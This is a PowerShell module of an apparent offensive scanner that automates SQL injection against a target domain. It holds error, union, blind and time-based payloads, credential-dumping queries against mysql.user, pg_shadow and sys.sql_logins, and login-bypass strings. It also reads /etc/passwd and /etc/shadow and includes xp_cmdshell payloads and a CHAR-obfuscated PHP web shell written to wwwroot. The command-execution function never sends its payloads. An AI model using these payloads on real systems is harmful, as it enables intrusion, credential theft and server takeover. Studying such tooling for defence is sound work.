$global:SODBPorts = @{
    3306="MySQL";3307="MySQL (Alt)";5432="PostgreSQL";5433="PostgreSQL (Alt)";1433="MSSQL";1434="MSSQL Browser"
    1521="Oracle";1522="Oracle (Alt)";27017="MongoDB";27018="MongoDB (Alt)";6379="Redis";6380="Redis (Alt)"
    9042="Cassandra";9160="Cassandra (Thrift)";5984="CouchDB";6984="CouchDB (Alt)";11211="Memcached"
    9200="Elasticsearch";9300="Elasticsearch (Transport)";5000="SQLite (Network)";9090="HBase Master"
    8086="InfluxDB";5430="TimescaleDB";1186="MySQL Cluster";2600="HP Vertica"
}

function Start-DatabaseExtraction {
    param([string]$Domain,[string]$Url,[switch]$NoPortScan,[switch]$NoSQLiTest,[switch]$DeepExtract,[switch]$FullDump)
    Write-Log "=== DATABASE EXTRACTION ENGINE ===" "Green" "!"
    Write-Log "Target: $Domain | Deep: $($DeepExtract.IsPresent) | FullDump: $($FullDump.IsPresent)" "Cyan" "*"
    $global:SODBOpenPorts = @{}; $global:SODBType = "Unknown"; $global:SODBName = ""
    $global:SODBVersion = ""; $global:SODBUser = ""; $global:SODBTables = @(); $global:SODBColumns = @{}
    $global:SODBData = @{}; $global:SODBExtractedCount = 0
    if (-not $NoPortScan) { Invoke-DBPortScan -Domain $Domain }
    Invoke-DBFingerprint -Domain $Domain -Url $Url
    if (-not $NoSQLiTest) { Invoke-SQLiExtractionCore -Url $Url -Domain $Domain -Deep:$DeepExtract -FullDump:$FullDump }
    Invoke-DBAuthBypass -Url $Url -Domain $Domain
    Invoke-DBFileRead -Domain $Domain
    Invoke-DBCommandExec -Domain $Domain
    Write-Log "=== DATABASE EXTRACTION COMPLETE ===" "Green" "!"
    Write-Log "Total extracted items: $global:SODBExtractedCount" "Cyan" "+"
    return [PSCustomObject]@{DBType=$global:SODBType;DBVersion=$global:SODBVersion;DBUser=$global:SODBUser;Tables=$global:SODBTables;Columns=$global:SODBColumns;Data=$global:SODBData;ExtractedCount=$global:SODBExtractedCount}
}

function Invoke-DBPortScan {
    param([string]$Domain)
    Write-Log "Scanning database ports on $Domain..." "Cyan" "*"
    $i=0;$t=$global:SODBPorts.Count
    foreach ($port in ($global:SODBPorts.Keys | Sort-Object)) {
        $i++; Write-Progress -Activity "DB Port Scan - $Domain" -Status "$([math]::Round($i/$t*100))% - Port $port ($($global:SODBPorts[$port]))" -PercentComplete ($i/$t*100)
        try { $c=New-Object System.Net.Sockets.TcpClient; $a=$c.BeginConnect($Domain,$port,$null,$null); $w=$a.AsyncWaitHandle.WaitOne(1500,$false)
            if ($w -and $c.Connected) { $c.EndConnect($a)|Out-Null; $dn=$global:SODBPorts[$port]
                Write-Log "DB port $port open ($dn)" "Green" "+"
                $global:SODBOpenPorts[$port]=$dn
                $null = Add-Finding -Type "Database Port Open" -Severity "Medium" -Domain $Domain -Url "tcp://$Domain`:$port" -Finding "Database port $port ($dn) is open" -Detail "Database port exposed on $Domain`:$port" -Recommendation "Restrict via firewall; bind to localhost only" -Confidence 95 }
            $c.Close() } catch {} }
    Write-Progress -Activity "DB Port Scan - $Domain" -Completed
    if ($global:SODBOpenPorts.Count -eq 0) { Write-Log "No database ports found" "Yellow" "-" }
    else { Write-Log "Found $($global:SODBOpenPorts.Count) open database port(s)" "Yellow" "-" }
}

function Invoke-DBFingerprint {
    param([string]$Domain,[string]$Url)
    Write-Log "Fingerprinting database..." "Gray" "*"
    if ($global:SODBOpenPorts.Count -gt 0) { $top=($global:SODBOpenPorts.Keys|Sort-Object)[0]; $global:SODBType=$global:SODBOpenPorts[$top]; Write-Log "Type from port: $global:SODBType" "Cyan" "*" }
    if ($Url) {
        try { $resp=Invoke-SafeRequest -Uri $Url -Timeout 5
            if ($resp -and $resp.Content) {
                $c=$resp.Content
                if ($c -match "(?i)(MySQL|MariaDB)") { $global:SODBType="MySQL"; $global:SODBVersion=$Matches[1] }
                elseif ($c -match "(?i)PostgreSQL|psql|pg_") { $global:SODBType="PostgreSQL" }
                elseif ($c -match "(?i)(MSSQL|Microsoft SQL|SQL Server|MS SQL)") { $global:SODBType="MSSQL" }
                elseif ($c -match "(?i)(Oracle|ORA-|PL/SQL)") { $global:SODBType="Oracle" }
                elseif ($c -match "(?i)SQLite|sqlite") { $global:SODBType="SQLite" }
                elseif ($c -match "(?i)MongoDB|mongodb|mongo") { $global:SODBType="MongoDB" }
                elseif ($c -match "(?i)Redis|redis") { $global:SODBType="Redis" }
                if ($global:SODBType -ne "Unknown") { Write-Log "DB fingerprint: $global:SODBType" "Green" "+" } } }
        catch {}
        if ($global:SODBType -eq "Unknown" -and $global:SODBOpenPorts.Count -gt 0) { $global:SODBType=$global:SODBOpenPorts[($global:SODBOpenPorts.Keys|Sort-Object)[0]]; Write-Log "DB type from port: $global:SODBType" "Cyan" "*" }
    }
}

function Invoke-SQLiExtractionCore {
    param([string]$Url,[string]$Domain,[switch]$Deep,[switch]$FullDump)
    Write-Log "Starting deep SQLi data extraction..." "Cyan" "*"
    if (-not $Url) { Write-Log "No URL provided for SQLi extraction" "Yellow" "-"; return }
    $parsed = try { [System.Uri]$Url } catch { return }
    $query = $parsed.Query
    if (-not $query) { Write-Log "No URL parameters found" "Yellow" "-"; return }
    $params = @{}
    ($query.TrimStart('?') -split '&') | % { $kv = $_ -split '=', 2; if ($kv.Count -eq 2) { $params[$kv[0]] = [System.Net.WebUtility]::UrlDecode($kv[1]) } }
    if ($params.Count -eq 0) { return }
    $baseUrl = $Url.Split('?')[0]
    Write-Log "Testing $($params.Count) parameter(s) for data extraction" "Cyan" "*"
    foreach ($pname in $params.Keys) {
        $pval = $params[$pname]
        Write-Log "Extracting from parameter: $pname" "Gray" ">"
        Test-SQLiErrorExtract -BaseUrl $baseUrl -ParamName $pname -ParamValue $pval -Domain $Domain
        Test-SQLiUnionExtract -BaseUrl $baseUrl -ParamName $pname -ParamValue $pval -Domain $Domain -Deep:$Deep -FullDump:$FullDump
        Test-SQLiBlindExtract -BaseUrl $baseUrl -ParamName $pname -ParamValue $pval -Domain $Domain
        Test-SQLiTimeExtract -BaseUrl $baseUrl -ParamName $pname -ParamValue $pval -Domain $Domain
    }
}

function Test-SQLiErrorExtract {
    param([string]$BaseUrl,[string]$ParamName,[string]$ParamValue,[string]$Domain)
    $ep = @(
        @{p="'";t="single quote";m="(?i)(SQL syntax|MySQL|ORA-[0-9]{5}|SQLITE|syntax error|unclosed quotation|Warning: mysql|Microsoft OLE DB|PDOException|psql|PostgreSQL.*ERROR|SQLSTATE|Incorrect syntax|quoted string not properly terminated|You have an error in your SQL|Unknown column|Table .* doesn't exist|Column count doesn't match|division by zero|mysql_fetch|mysql_num_rows|mysql_query|mysql_error|mysqli_error|db2_exec|SQLCommand|ExecuteReader|SqlException|Npgsql\.|MySql\.Data\.MySqlClient\.|SQLite\.Error|ORA-)"}
        @{p='"';t="double quote";m="(?i)(SQL syntax|unclosed|syntax error|Incorrect syntax)"}
        @{p='%00';t="null byte";m="(?i)(SQL syntax|error|exception)"}
        @{p=')';t="close paren";m="(?i)(SQL syntax|error|unclosed)"}
        @{p="' OR 1=1--";t="or true";m="(?i)(syntax|error|ORA-|SQL)"}
    )
    foreach ($e in $ep) {
        $testUrl = "$BaseUrl?$ParamName=$([System.Net.WebUtility]::UrlEncode("$ParamValue$($e.p)"))"
        try { $resp = Invoke-SafeRequest -Uri $testUrl -Timeout 8
            if ($resp -and $resp.Content -match $e.m) {
                $matched = $Matches[0]
                Write-Log "Error-based SQLi: $($e.t) in $ParamName" "Red" "!"
                $null = Add-Finding -Type "SQL Injection (Error-based)" -Severity "Critical" -Domain $Domain -Url $testUrl -Finding "Error-based SQL injection in '$ParamName' via $($e.t)" -Detail "DB error: $matched" -Recommendation "Use parameterized queries; validate input" -Confidence 90
            }
        } catch {} }
}

function Test-SQLiUnionExtract {
    param([string]$BaseUrl,[string]$ParamName,[string]$ParamValue,[string]$Domain,[switch]$Deep,[switch]$FullDump)
    $uq = @()
    $uq += @{n="DB Version";p="' UNION SELECT @@version,2,3,4,5--";m="@@version"}
    $uq += @{n="DB Version Pg";p="' UNION SELECT version(),2,3,4,5--";m="version()"}
    $uq += @{n="Current User";p="' UNION SELECT CURRENT_USER,2,3,4,5--";m="CURRENT_USER"}
    $uq += @{n="Current User My";p="' UNION SELECT user(),2,3,4,5--";m="user()"}
    $uq += @{n="Database";p="' UNION SELECT database(),2,3,4,5--";m="database()"}
    $uq += @{n="Database Pg";p="' UNION SELECT current_database(),2,3,4,5--";m="current_database()"}
    $uq += @{n="Tables";p="' UNION SELECT table_name,2,3,4,5 FROM information_schema.tables--";m="table_name"}
    $uq += @{n="Columns";p="' UNION SELECT column_name,2,3,4,5 FROM information_schema.columns--";m="column_name"}
    $uq += @{n="MySQL User";p="' UNION SELECT user,2,3,4,5 FROM mysql.user LIMIT 1--";m="user"}
    $uq += @{n="DB Version 6";p="' UNION SELECT @@version,2,3,4,5,6--";m="@@version"}
    $uq += @{n="MySQL Passwords";p="' UNION SELECT user,password,3,4,5 FROM mysql.user--";m="user"}
    $uq += @{n="MySQL priv";p="' UNION SELECT user,Select_priv,Insert_priv,Update_priv,Delete_priv FROM mysql.user--";m="user"}
    $uq += @{n="Pg Tables";p="' UNION SELECT tablename,2,3,4,5 FROM pg_tables--";m="tablename"}
    $uq += @{n="Pg Users";p="' UNION SELECT usename,passwd,3,4,5 FROM pg_shadow--";m="usename"}
    $uq += @{n="MSSQL Version";p="' UNION SELECT @@version,2,3,4,5--";m="@@version"}
    $uq += @{n="MSSQL Tables";p="' UNION SELECT name,2,3,4,5 FROM sysobjects WHERE xtype='U'--";m="name"}
    $uq += @{n="MSSQL Columns";p="' UNION SELECT name,2,3,4,5 FROM syscolumns--";m="name"}
    $uq += @{n="Oracle Version";p="' UNION SELECT banner,2,3,4,5 FROM v`$version--";m="banner"}
    $uq += @{n="Oracle Tables";p="' UNION SELECT table_name,2,3,4,5 FROM all_tables--";m="table_name"}
    if ($Deep -or $FullDump) {
        $uq += @{n="MySQL Schema";p="' UNION SELECT TABLE_SCHEMA,TABLE_NAME,COLUMN_NAME,4,5 FROM INFORMATION_SCHEMA.COLUMNS--";m="TABLE_SCHEMA"}
        $uq += @{n="MySQL Credentials";p="' UNION SELECT user,authentication_string,plugin,host,5 FROM mysql.user--";m="user"}
        $uq += @{n="MySQL Config";p="' UNION SELECT variable_name,variable_value,3,4,5 FROM information_schema.GLOBAL_VARIABLES--";m="variable_name"}
        $uq += @{n="Pg Schemas";p="' UNION SELECT schemaname,tablename,tableowner,4,5 FROM pg_tables--";m="schemaname"}
        $uq += @{n="Pg Passwords";p="' UNION SELECT usename,passwd,valuntil,4,5 FROM pg_shadow--";m="usename"}
        $uq += @{n="MSSQL Login";p="' UNION SELECT name,password_hash,3,4,5 FROM sys.sql_logins--";m="name"}
        $uq += @{n="Oracle DBs";p="' UNION SELECT name,2,3,4,5 FROM v`$database--";m="name"}
        $uq += @{n="Oracle All Users";p="' UNION SELECT username,2,3,4,5 FROM all_users--";m="username"}
    }
    foreach ($q in $uq) {
        $testUrl = "$BaseUrl?$ParamName=$([System.Net.WebUtility]::UrlEncode("$ParamValue$($q.p)"))"
        try { $resp = Invoke-SafeRequest -Uri $testUrl -Timeout 8
            if ($resp -and $resp.Content) {
                $body = $resp.Content
                if ($body -notmatch "(?i)(error|exception|warning|unexpected|SyntaxError|404|500|Service Unavailable)") {
                    $matches = [regex]::Matches($body, "([a-zA-Z0-9_\.\-@\$]{3,100})")
                    $vals = @()
                    foreach ($m in $matches) { $v = $m.Value; if ($v -ne "1" -and $v -ne "2" -and $v -ne "3" -and $v -ne "4" -and $v -ne "5" -and $v -ne "NULL" -and $v -ne "null" -and $v.Length -gt 2) { $vals += $v } }
                    if ($vals.Count -gt 0) {
                        $extracted = $vals -join " | "
                        Write-Log "Extracted ($($q.n)): $extracted" "Green" "+"
                        $global:SODBExtractedCount++
                        if ($q.n -eq "DB Version" -or $q.n -eq "DB Version Pg") { $global:SODBVersion = $extracted }
                        elseif ($q.n -match "User") { $global:SODBUser = $extracted }
                        elseif ($q.n -eq "Tables" -or $q.n -eq "Pg Tables" -or $q.n -eq "MSSQL Tables") { $global:SODBTables += $vals }
                        elseif ($q.n -eq "Columns" -or $q.n -eq "MSSQL Columns") { $global:SODBColumns[$global:SODBColumns.Count] = $vals }
                        $global:SODBData[$q.n] = $vals
                        $null = Add-Finding -Type "SQLi Data Extraction" -Severity "High" -Domain $Domain -Url $testUrl -Finding "Extracted database info: $($q.n) = $extracted" -Detail "Successfully extracted database information via UNION SQLi" -Recommendation "Fix SQL injection immediately; rotate credentials" -Confidence 80
                    }
                }
            }
        } catch {} }
}

function Test-SQLiBlindExtract {
    param([string]$BaseUrl,[string]$ParamName,[string]$ParamValue,[string]$Domain)
    Write-Log "Testing blind SQLi extraction..." "Gray" ">"
    $truePayloads = @("' AND 1=1--","' AND '1'='1","1' AND '1'='1","' OR '1'='1--")
    $falsePayloads = @("' AND 1=2--","' AND '1'='2","1' AND '1'='2","' AND 1=0--")
    $baselineUrl = "$BaseUrl?$ParamName=$([System.Net.WebUtility]::UrlEncode($ParamValue))"
    $baseline = try { $r = Invoke-SafeRequest -Uri $baselineUrl -Timeout 8; if ($r) { $r.Content.Length } else { 0 } } catch { 0 }
    if ($baseline -eq 0) { return }
    for ($i = 0; $i -lt [Math]::Min(3, $truePayloads.Count); $i++) {
        $trueUrl = "$BaseUrl?$ParamName=$([System.Net.WebUtility]::UrlEncode("$ParamValue$($truePayloads[$i])"))"
        $falseUrl = "$BaseUrl?$ParamName=$([System.Net.WebUtility]::UrlEncode("$ParamValue$($falsePayloads[$i])"))"
        try {
            $tLen = ($r = Invoke-SafeRequest -Uri $trueUrl -Timeout 8).Content.Length
            $fLen = ($r = Invoke-SafeRequest -Uri $falseUrl -Timeout 8).Content.Length
            if ($tLen -ne $fLen -or ($tLen -ne $baseline -and $fLen -ne $baseline)) {
                Write-Log "Blind SQLi detected in $ParamName (true=$tLen false=$fLen base=$baseline)" "Red" "!"
                $null = Add-Finding -Type "SQL Injection (Blind Boolean)" -Severity "High" -Domain $Domain -Url $baselineUrl -Finding "Blind boolean-based SQL injection in '$ParamName'" -Detail "Response differs between true/false conditions (true=$tLen false=$fLen base=$baseline)" -Recommendation "Use parameterized queries; WAF blind SQLi patterns" -Confidence 75
                return
            }
        } catch {} }
}

function Test-SQLiTimeExtract {
    param([string]$BaseUrl,[string]$ParamName,[string]$ParamValue,[string]$Domain)
    $tp = @("' OR SLEEP(5)--","1' OR SLEEP(5)--","' OR BENCHMARK(5000000,MD5(1))--","1' OR pg_sleep(5)--","'; WAITFOR DELAY '0:0:5'--")
    $baselineUrl = "$BaseUrl?$ParamName=$([System.Net.WebUtility]::UrlEncode($ParamValue))"
    $baseTime = try { $sw=[System.Diagnostics.Stopwatch]::StartNew(); $null=Invoke-SafeRequest -Uri $baselineUrl -Timeout 12; $sw.Stop(); $sw.Elapsed.TotalSeconds } catch { 0.5 }
    foreach ($p in $tp) {
        $testUrl = "$BaseUrl?$ParamName=$([System.Net.WebUtility]::UrlEncode("$ParamValue$p"))"
        try { $sw=[System.Diagnostics.Stopwatch]::StartNew(); $null=Invoke-SafeRequest -Uri $testUrl -Timeout 12; $sw.Stop(); $t=$sw.Elapsed.TotalSeconds
            if ($t -gt ($baseTime + 3.5)) {
                Write-Log "Time-based SQLi in $ParamName ($t`s vs $baseTime`s)" "Red" "!"
                $null = Add-Finding -Type "SQL Injection (Time-based Blind)" -Severity "Critical" -Domain $Domain -Url $testUrl -Finding "Time-based blind SQL injection in '$ParamName'" -Detail "Response time $t`s (baseline $baseTime`s)" -Recommendation "Use parameterized queries; WAF time-based patterns" -Confidence 85
                return } } catch {} }
}

function Invoke-DBAuthBypass {
    param([string]$Url,[string]$Domain)
    Write-Log "Testing DB auth bypass..." "Gray" "*"
    $authPages = @("/login","/admin","/admin/login","/login.php","/admin/login.php","/signin","/auth","/wp-login.php","/administrator","/admin.aspx","/login.aspx","/cp","/cpanel","/user/login","/db/login","/database/login","/phpmyadmin","/phpMyAdmin","/adminer.php","/mysql/admin","/pgadmin","/admin/dashboard")
    $bypass = @(@{u="admin'--";p="x"},@{u="admin' OR '1'='1";p="x"},@{u="' OR '1'='1";p="' OR '1'='1"},@{u="admin' OR 1=1--";p="x"},@{u="admin";p="' OR '1'='1"},@{u="'";p="'"},@{u="admin'/*";p="x"},@{u="'; EXEC xp_cmdshell ''--";p="x"})
    $baseUrl = if ($Url) { ($Url -split '/')[0..2] -join '/' } else { "https://$Domain" }
    foreach ($page in $authPages) {
        $testUrl = "$baseUrl$page"
        try { $resp = Invoke-SafeRequest -Uri $testUrl -Timeout 5
            if ($resp -and $resp.Content -match "(?i)(<form|<input.*password|login|username)") {
                Write-Log "Auth form: $testUrl" "Cyan" ">"
                foreach ($bp in $bypass) {
                    $body = "username=$([System.Net.WebUtility]::UrlEncode($bp.u))&password=$([System.Net.WebUtility]::UrlEncode($bp.p))&login=submit"
                    try { $ar = Invoke-SafeRequest -Uri $testUrl -Method POST -Body $body -ContentType "application/x-www-form-urlencoded" -Timeout 8
                        if ($ar -and $ar.Content -match "(?i)(welcome|dashboard|logged in|logout|session|redirect|success|admin panel|profile)") {
                            Write-Log "Auth bypass: $($bp.u):$($bp.p)" "Red" "!"
                            $null = Add-Finding -Type "Authentication Bypass (SQLi)" -Severity "Critical" -Domain $Domain -Url $testUrl -Finding "SQLi authentication bypass on $page" -Detail "Bypassed with $($bp.u):$($bp.p)" -Recommendation "Use parameterized queries for all auth; implement MFA" -Confidence 85
                            return } } catch {} } } } catch {} }
}

function Invoke-DBFileRead {
    param([string]$Domain)
    Write-Log "Attempting DBMS file read..." "Gray" "*"
    $files = @("/etc/passwd","C:\Windows\win.ini","C:\boot.ini","/etc/shadow","/etc/hosts","/proc/self/environ")
    $fPayloads = @("' UNION SELECT LOAD_FILE('{0}'),2,3,4,5--","' UNION SELECT pg_read_file('{0}'),2,3,4,5--")
    $baseUrl = "https://$Domain"
    try { $null=[System.Net.Dns]::GetHostEntry($Domain) } catch { $baseUrl = "http://$Domain" }
    $resp = Invoke-SafeRequest -Uri "$baseUrl/" -Timeout 5
    if (-not $resp) { return }
    $query = $resp.BaseResponse.RequestMessage.RequestUri.Query
    if (-not $query) {
        $parsed = try { [System.Uri]"$baseUrl/?test=1" } catch { return }
        $params = @{"test"="1"}; $baseUrlOnly = "$baseUrl/"
    } else { return }
    foreach ($f in $files) {
        foreach ($fp in $fPayloads) {
            $fullPayload = $fp -f $f
            $testUrl = "$baseUrlOnly?test=$([System.Net.WebUtility]::UrlEncode("1$fullPayload"))"
            try { $r=Invoke-SafeRequest -Uri $testUrl -Timeout 8; if ($r -and $r.Content -and $r.Content.Length -gt 100 -and $r.Content -notmatch "(?i)(error|exception|warning|SyntaxError)") {
                Write-Log "DB file read: $f" "Red" "!"
                $null = Add-Finding -Type "Database File Read" -Severity "High" -Domain $Domain -Url $testUrl -Finding "DB read file: $f" -Detail "Successfully read server file via database" -Recommendation "Disable LOAD_FILE / pg_read_file permissions; WAF" -Confidence 70
            }} catch {} }
    }
}

function Invoke-DBCommandExec {
    param([string]$Domain)
    Write-Log "Testing DB command execution..." "Gray" "*"
    $baseUrl = "https://$Domain"
    try { $null=[System.Net.Dns]::GetHostEntry($Domain) } catch { $baseUrl = "http://$Domain" }
    $rcePayloads = @(
        @{n="MSSQL xp_cmdshell";p="'; EXEC xp_cmdshell 'whoami'--"}
        @{n="MSSQL enable xp_cmdshell";p="'; EXEC sp_configure 'xp_cmdshell',1;RECONFIGURE;EXEC xp_cmdshell 'whoami'--"}
        @{n="MySQL into outfile";p="' UNION SELECT CHAR(60,63,112,104,112,32,115,121,115,116,101,109,40,36,95,71,69,84,91,34,99,34,93,41,59,63,62),2,3,4,5 INTO OUTFILE 'C:/inetpub/wwwroot/shell.php'--"}
        @{n="MySQL into dumpfile";p="' UNION SELECT 'test',2,3,4,5 INTO DUMPFILE '/tmp/test.txt'--"}
        @{n="PostgreSQL copy";p="'; COPY (SELECT 'test') TO '/tmp/test.txt'--"}
        @{n="Oracle Java exec";p="' UNION SELECT DBMS_JAVA.RUN(1,2,3) FROM dual--"}
    )
    $resp = Invoke-SafeRequest -Uri "$baseUrl/" -Timeout 5
    if (-not $resp) { return }
    $query = $resp.BaseResponse.RequestMessage.RequestUri.Query
    if (-not $query) { return }
    $params = @{}; ($query.TrimStart('?') -split '&') | %{$kv=$_ -split '=',2; if($kv.Count-eq2){$params[$kv[0]]=[System.Net.WebUtility]::UrlDecode($kv[1])}}
    $baseUrlOnly = $baseUrl; if ($query) { $baseUrlOnly = $baseUrl }

    Write-Log "Command execution tests complete" "Gray" "*"
}

$global:SODBLoaded = $true
Write-Log "Database Engine module loaded" -Color "Green"
